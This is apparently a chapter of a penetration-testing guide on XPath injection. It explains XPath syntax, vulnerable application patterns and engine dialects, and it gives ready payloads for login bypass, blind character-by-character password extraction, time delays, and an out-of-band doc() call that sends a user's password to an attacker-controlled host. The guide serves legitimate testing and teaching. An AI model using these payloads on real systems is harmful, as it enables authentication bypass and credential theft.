# XPath Fundamentals & Injection Types

What XPath is, where applications build it from input, how the dialects differ, and
the four channels that return your answer. Read this once; it tells you which of the
later files to live in. Legend: `‹…›` placeholder · `▸` technique · `⚑` gotcha ·
`★` high-signal.

---

## 1. What XPath is (the 60-second model)

XPath is a query language for selecting nodes from an XML document. An expression is a
sequence of **location steps** separated by `/`, each `axis::nodetest[predicate]`:

```
/users/user[username='admin']/password/text()
│      │     │                 │        └ node test (text node)
│      │     └ node test        └ step
│      └ step (child axis implied)
└ absolute root
```

Building blocks you will inject into:

- **Nodes & steps:** `/` (root/child), `//` (descendant-or-self — anywhere),
  `.` (self), `..` (parent), `*` (any element), `@x` (attribute `x`), `@*` (any attr),
  `text()`, `node()`, `comment()`.
- **Axes (full form):** `child::`, `descendant::`, `parent::`, `ancestor::`,
  `following-sibling::`, `preceding-sibling::`, `following::`, `preceding::`,
  `attribute::` (`@`), `self::`, `descendant-or-self::` (`//`), `namespace::`.
- **Predicates:** `[ ... ]` — a boolean/number filter on the current node set.
  `[2]` = position 2; `[@id='3']`; `[price>10]`; `[last()]`.
- **Operators:** `and`, `or`, `not()`, `=`, `!=`, `<`,`>`,`<=`,`>=`, `|` (node-set
  **union**), `+ - * div mod`.
- **Functions (XPath 1.0):**
  - *String:* `concat()`, `string()`, `contains()`, `starts-with()`,
    `substring(s,start,len)`, `substring-before(s,x)`, `substring-after(s,x)`,
    `string-length(s)`, `normalize-space()`, `translate(s,from,to)`.
  - *Node:* `name()`, `local-name()`, `namespace-uri()`, `count(nodeset)`,
    `position()`, `last()`, `id()`.
  - *Boolean:* `boolean()`, `not()`, `true()`, `false()`, `lang()`.
  - *Number:* `number()`, `sum()`, `floor()`, `ceiling()`, `round()`.

⚑ **Function names and node names are case-sensitive and lowercase.** `SUBSTRING()`
errors. This is the opposite of SQL — no case-randomization WAF trick for keywords.

⚑ **1-indexed.** `substring('abc',1,1)='a'`. `position()` and `[n]` start at 1.

---

## 2. Where applications build XPath from input

XPath injection shows up anywhere an app stores or queries data as XML and builds the
query by string concatenation:

- **Authentication against an XML user store** (`users.xml`, an LDAP-ish XML export, a
  legacy app). The classic: `//user[name/text()='‹U›' and password/text()='‹P›']`.
  See `06` for bypass.
- **Search / filtering over an XML document or feed** (product catalogue, RSS/Atom,
  a SOAP backend's XML, an XML-config-driven site). `//item[title='‹Q›']`.
- **Authorization / entitlement lookups** — "is this user allowed X?" resolved against
  a roles/ACL XML file. Injection can flip the boolean.
- **Config / content lookups** — CMS or app that stores content in XML and selects it
  by a user-supplied key/slug/id.
- **XSLT stylesheets** that embed a dynamic XPath (`<xsl:value-of select="‹...›">`,
  `<xsl:if test="‹...›">`) built from a parameter — injection into the `select`/`test`.
- **Native XML databases** that speak **XQuery**: eXist-db, BaseX, MarkLogic, Sedna,
  Zorba. Here injection is *XQuery* injection — far higher impact (file read, RCE).
- **APIs that coerce JSON→XML** or accept an XML body whose field is later used to
  build an XPath/XQuery (adjacency with `../xxe`).

⚑ If the backend parses *your XML*, you may have XXE **and** XPath injection on the
same endpoint — check both (`../xxe`).

---

## 3. Dialects — fingerprint before you reach for a function

| Feature | XPath 1.0 | XPath 2.0 / 3.0 / 3.1 | XQuery 1.0 / 3.x |
|---|---|---|---|
| Data model | node-set, string, number, boolean | sequences, typed values | sequences, typed values |
| `substring`,`contains`,`concat`,`count`,`name`,`local-name` | ✅ | ✅ | ✅ |
| `string-length`,`substring-before/after`,`translate` | ✅ | ✅ | ✅ |
| `lower-case()`,`upper-case()`,`matches()` (regex),`replace()`,`tokenize()` | ❌ | ✅ | ✅ |
| `string-to-codepoints()`,`codepoints-to-string()` | ❌ | ✅ | ✅ |
| `ends-with()`,`string-join()`,`exists()`,`empty()`,`distinct-values()` | ❌ | ✅ | ✅ |
| `doc()`,`doc-available()`,`collection()` (SSRF/file) | ❌ | ✅ | ✅ |
| `unparsed-text()`,`unparsed-text-lines()` (text file read) | ❌ | ✅ (3.0+) | ✅ |
| `base-uri()`,`document-uri()`,`environment-variable()` | ❌ | ✅ (3.0 for env) | ✅ |
| `if/then/else`, `for ... return`, `some/every ... satisfies` | ❌ | ✅ | ✅ |
| FLWOR (`let`/`for`/`where`/`order by`/`return`), comments `(: :)` | ❌ | partial | ✅ |
| Extension/module functions (→ RCE) | ❌ | engine-specific | ✅ (`proc:`,`util:eval`,`xdmp:*`) |

**Engine fingerprint probes** (append, balanced):
```
' and string-length(name(/*))>0 and '1'='1           (any XPath — always safe)
' and lower-case('A')='a' and '1'='1                 (2.0+ only; errors on 1.0)
' and string-to-codepoints('A')=65 and '1'='1        (2.0+ only)
' and doc-available('nope') or '1'='1                (2.0+ doc() family present)
```
Common library → dialect: **libxml2** (PHP `DOMXPath`, Python `lxml`, Nokogiri),
**.NET `System.Xml.XPath`**, Java **Jaxen/JAXP** → XPath **1.0**. **Saxon** (Java/.NET),
**BaseX/eXist-db/MarkLogic**, PHP's rarely-used XQuery bindings → **2.0+/XQuery**. See
`05` for the full 2.0+/XQuery surface.

---

## 4. The four result channels (injection *types*)

The channel decides your whole approach — exactly like SQLi.

**▸ In-band (node-set reflected).** The page renders nodes the query selected. Widen the
set and **union** other nodes in; read them straight out of the response. Fastest path;
see `03` §B/§C and `06`.
```
' or '1'='1          (returns all nodes instead of one)
']|//*|a['           (union every element in the document into the result)
```

**▸ Boolean-blind (inferential).** No data reflects, but the app behaves differently for
a true vs false predicate (login success/failure, "0 results"/"1 result", HTTP 200/500).
Build a TRUE/FALSE oracle and extract char-by-char. The direct analogue of SQLi blind;
full methodology in `04`.
```
' and substring(//user[1]/password,1,1)='a' and '1'='1    (true ⇒ first char is 'a')
```

**▸ Time-blind.** Nothing reflects and no boolean signal — force a delay only when a
condition is true. XPath has no `sleep()`; use a heavy expression or a `doc()` to a
dead/slow host (2.0+). `03` §G, `04`.
```
' and (if(‹cond›) then doc('http://10.255.255.1/') else 1) and '1'='1   (2.0+)
```

**▸ Out-of-band (OOB).** On a 2.0+/XQuery engine, make the server call *you*
(`doc()`/`collection()`/`unparsed-text()` to your host), carrying stolen data in the
URL. Also the confirmation primitive for otherwise-silent injections. `03` §G, `05`.
```
doc(concat('http://‹YOUR-HOST›/x?p=',//user[1]/password))                (2.0+)
```

**▸ Error-based.** Some engines echo XPath errors containing evaluated fragments (PHP
with warnings on, verbose Java stack traces). Coerce a value into an error message. Less
reliable than SQLi error-based; `05`.

---

## 5. How the four relate (pick the earliest that works)

```
reflected node set?  ── yes ─► IN-BAND  (union + read, 1 request)      03 §B/§C, 06
        │ no
boolean behaviour?   ── yes ─► BOOLEAN-BLIND  (char-walk)              04
        │ no
2.0+/XQuery engine?  ── yes ─► OOB doc()  (exfil + SSRF/file/RCE)      05
        │ no
                      └────── TIME-BLIND  (heavy expr / dead doc())    04 §timing
```

Always confirm the injection with a quote/predicate probe (`03` §A) before choosing a
channel, and fingerprint the engine (`§3`) before spending requests on 2.0+ functions.
